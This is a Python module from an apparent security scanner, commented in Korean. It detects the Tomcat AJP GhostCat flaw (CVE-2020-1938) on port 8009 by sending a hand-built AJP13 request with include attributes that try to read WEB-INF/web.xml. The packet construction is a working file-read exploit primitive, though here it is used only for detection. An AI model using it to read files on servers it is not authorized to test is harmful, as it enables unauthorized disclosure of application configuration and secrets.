# -*- coding: utf-8 -*-
"""
AJP / GhostCat (CVE-2020-1938) 탐지 — 탐지 전용

8009(AJP13) 포트는 일반 배너/HTTP 식별 대신 이 모듈이 전담한다(takeover).
Tomcat 기본 파일 WEB-INF/web.xml 한 건만 include 속성으로 요청해 파일 내용이
돌아오는지로 취약/양호를 판정한다. 민감 파일 읽기·추가 요청·명령 실행은 하지 않는다.
"""
import struct
from typing import Optional

from scanscope.checks import Check, Result

GHOSTCAT_TARGET = "/WEB-INF/web.xml"  # Tomcat 모든 배포에 존재하는 표준 배포 서술자


def ajp_string(value: Optional[str]) -> bytes:
    """AJP13 문자열: 2바이트 길이 + 바이트 + NUL. None 은 0xFFFF."""
    if value is None:
        return b"\xff\xff"
    data = value.encode("utf-8")
    return struct.pack(">H", len(data)) + data + b"\x00"


def ajp_forward_request(host: str, port: int, uri: str, attributes: list) -> bytes:
    """AJP13 Forward Request(GET) 패킷 한 개."""
    body = b"\x02"                       # prefix_code = 2 (forward request)
    body += b"\x02"                      # method = 2 (GET)
    body += ajp_string("HTTP/1.1")       # protocol
    body += ajp_string(uri)              # req_uri
    body += ajp_string(host)             # remote_addr
    body += ajp_string(host)             # remote_host
    body += ajp_string(host)             # server_name
    body += struct.pack(">H", port)      # server_port
    body += b"\x00"                      # is_ssl = false
    body += struct.pack(">H", 1)         # num_headers = 1
    body += b"\xa0\x0b"                  # header code: Host (SC_REQ_HOST)
    body += ajp_string(host)             # Host value
    for name, value in attributes:       # req_attribute = 0x0A
        body += b"\x0a" + ajp_string(name) + ajp_string(value)
    body += b"\xff"                      # attributes terminator
    return b"\x12\x34" + struct.pack(">H", len(body)) + body


def ajp_read_packets(sock, limit: int, wait: float) -> list:
    """서버가 보낸 AJP 응답에서 (prefix_type, payload) 들을 뽑는다."""
    sock.settimeout(wait)
    buffer = bytearray()
    try:
        while len(buffer) < limit:
            chunk = sock.recv(4096)
            if not chunk:
                break
            buffer += chunk
    except OSError:  # socket.timeout 포함
        pass
    packets, i = [], 0
    while i + 4 <= len(buffer):
        if buffer[i] != 0x41 or buffer[i + 1] != 0x42:  # 서버 패킷 매직 "AB"
            break
        length = struct.unpack(">H", buffer[i + 2:i + 4])[0]
        payload = bytes(buffer[i + 4:i + 4 + length])
        if not payload:
            break
        packets.append((payload[0], payload[1:]))
        i += 4 + length
    return packets


class GhostCat(Check):
    id = "ajp-ghostcat"
    name = "AJP GhostCat (CVE-2020-1938)"
    description = "8009 AJP 커넥터 노출 + WEB-INF/web.xml 읽기 가능 여부"
    severity = "critical"
    order = 10
    ports = [8009]
    takeover = True   # 이 포트는 일반 식별 대신 이 모듈이 전담

    def run(self, target):
        target.detected = "ajp"
        target.responded = "ajp"
        results = [Result.info("AJP 커넥터 노출(8009)")]
        status, detail = self.ghostcat(target.ip, target.port)
        if status == "vuln":
            results.append(Result.vulnerable(f"GhostCat 취약(CVE-2020-1938): {detail}"))
        elif status == "safe":
            results.append(Result.safe(f"GhostCat 양호: {detail}"))
            target.responded = "ajp,ghostcat"
        else:
            results.append(Result.unknown(f"GhostCat 확인 필요: {detail}"))
            if "응답 없음" in detail:
                target.detected = "unknown"
        return results

    def ghostcat(self, ip: str, port: int) -> tuple:
        """include 속성으로 WEB-INF/web.xml 을 요청해 파일 본문이 돌아오면 취약,
        본문 없이 거부/오류면 양호, AJP 응답이 불명확하면 확인 필요."""
        attributes = [
            ("javax.servlet.include.request_uri", "/"),
            ("javax.servlet.include.path_info", GHOSTCAT_TARGET),
            ("javax.servlet.include.servlet_path", "/"),
        ]
        packet = ajp_forward_request(ip, port, "/", attributes)
        try:
            sock = self.connect(ip, port)
        except OSError as e:
            return "unknown", f"AJP 접속 실패: {self.error_text(e)}"
        try:
            with sock:
                sock.sendall(packet)
                packets = ajp_read_packets(sock, self.cfg.max_bytes, self.cfg.probe_wait)
        except OSError as e:
            return "unknown", f"AJP 통신 오류: {self.error_text(e)}"
        if not packets:
            return "unknown", "AJP13 응답 없음(비 AJP 서비스일 수 있음)"

        status_code = None
        body = bytearray()
        for ptype, payload in packets:
            if ptype == 4 and len(payload) >= 2:        # Send Headers: 상태 코드
                status_code = struct.unpack(">H", payload[:2])[0]
            elif ptype == 3 and len(payload) >= 2:      # Send Body Chunk: 본문
                chunk_len = struct.unpack(">H", payload[:2])[0]
                body += payload[2:2 + chunk_len]
        text = bytes(body).decode("utf-8", "replace")
        if "<web-app" in text or ("<?xml" in text and "web-app" in text):
            return "vuln", "AJP include 속성으로 WEB-INF/web.xml 본문 반환 — GhostCat 취약"
        if status_code in (403, 404, 400, 500) or not body:
            where = f"HTTP {status_code}" if status_code else "본문 없음"
            return "safe", f"AJP include 파일 읽기 거부({where}) — 패치/비취약 추정"
        return "unknown", f"AJP 응답 수신했으나 web.xml 미확인(HTTP {status_code or '?'})"
